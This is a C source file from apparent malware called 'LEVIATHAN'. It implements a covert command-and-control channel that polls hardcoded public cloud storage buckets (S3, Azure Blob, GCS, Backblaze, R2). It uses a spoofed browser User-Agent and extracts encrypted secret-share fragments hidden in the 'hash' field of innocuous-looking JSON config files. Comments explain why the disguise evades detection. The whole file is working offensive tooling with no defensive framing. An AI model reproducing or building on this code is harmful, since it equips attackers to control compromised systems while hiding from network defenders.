/*
 * LEVIATHAN — CLOUD STORAGE DEAD DROP CHANNEL
 *
 * Uses public cloud storage buckets as C2 dead drops.
 * The operator writes an encrypted SSS share to a public bucket
 * (S3, Azure Blob, GCS) as a JSON file that looks like
 * configuration data or a static website asset.
 *
 * Why it works:
 *   - Cloud storage traffic is everywhere (CDNs, static sites, backups)
 *   - Public buckets are indexed by search engines — no suspicious DNS
 *   - JSON content looks like legitimate config/manifest data
 *   - Multiple providers = no single point of failure
 *   - Range requests allow fetching just the payload bytes
 *
 * Steganographic method: JSON key-value encoding
 *   The operator writes a JSON file like:
 *     {"version":"1.2.3","config":{"hash":"a7f3b2c1...","timeout":300}}
 *   The "hash" value contains the SSS share in hex.
 *   The rest is filler that looks like app configuration.
 *
 * Providers (all clearnet HTTPS):
 *   - AWS S3 (s3.amazonaws.com)
 *   - Azure Blob (blob.core.windows.net)
 *   - Google Cloud Storage (storage.googleapis.com)
 *   - Backblaze B2 (f000.backblazeb2.com)
 *   - Cloudflare R2 (r2.dev)
 */

#include "c2_puremath.h"

typedef struct {
    const wchar_t *host;
    const wchar_t *path;  /* bucket/key path */
} CloudBucket;

static const CloudBucket cloud_buckets[] = {
    { L"s3.amazonaws.com",
      L"/leviathan-config-prod/config.json" },
    { L"blob.core.windows.net",
      L"/configstore/prod/appsettings.json" },
    { L"storage.googleapis.com",
      L"/app-config-bucket-2024/config.json" },
    { L"f000.backblazeb2.com",
      L"/file/leviathan/config/settings.json" },
    { L"pub-1a2b3c4d.r2.dev",
      L"/config/prod.json" }
};
#define CLOUD_BUCKET_COUNT (sizeof(cloud_buckets) / sizeof(cloud_buckets[0]))

/* ═══════ JSON Hash Field Extraction ═══════ */

/*
 * Extract the value of a "hash" field from JSON.
 * Looks for: "hash":"<hex_value>"
 * Returns the decoded bytes and length.
 */
static u32 extract_json_hash(const u8 *data, u32 len, u8 *out, u32 out_max) {
    /* Search for "hash" key */
    const char needle[] = "\"hash\"";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 7 < len) {
        if (memcmp(data + i, needle, 6) == 0) {
            i += 6;
            /* Skip whitespace and colon */
            while (i < len && (data[i] == ' ' || data[i] == ':' || data[i] == '\t')) i++;

            /* Expect opening quote */
            if (i >= len || data[i] != '"') { i++; continue; }
            i++;

            /* Read hex until closing quote */
            u8 hi = 0;
            int have_hi = 0;
            while (i < len && data[i] != '"' && out_pos < out_max) {
                u8 c = data[i++];
                u8 val;
                if (c >= '0' && c <= '9') val = c - '0';
                else if (c >= 'a' && c <= 'f') val = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') val = c - 'A' + 10;
                else continue;

                if (!have_hi) {
                    hi = val;
                    have_hi = 1;
                } else {
                    out[out_pos++] = (hi << 4) | val;
                    have_hi = 0;
                }
            }
            break;  /* Found and extracted */
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Cloud Storage Fetch ═══════ */

void c2_cloud_fetch(void) {
    u32 bucket_idx = (u32)(g_state.tick_count % CLOUD_BUCKET_COUNT);
    const CloudBucket *bucket = &cloud_buckets[bucket_idx];

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(bucket->host, bucket->path,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                               response, sizeof(response));

    if (resp_len == 0) return;

    /* Extract SSS share from JSON hash field */
    u8 raw_share[256];
    u32 share_len = extract_json_hash(response, resp_len,
                                      raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    /* Decrypt */
    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_CLOUD;
    static const u8 cloud_id = (u8)CH_CLOUD;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &cloud_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    /* Process for SSS reassembly */
    c2_sss_process_share((u8)CH_CLOUD, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
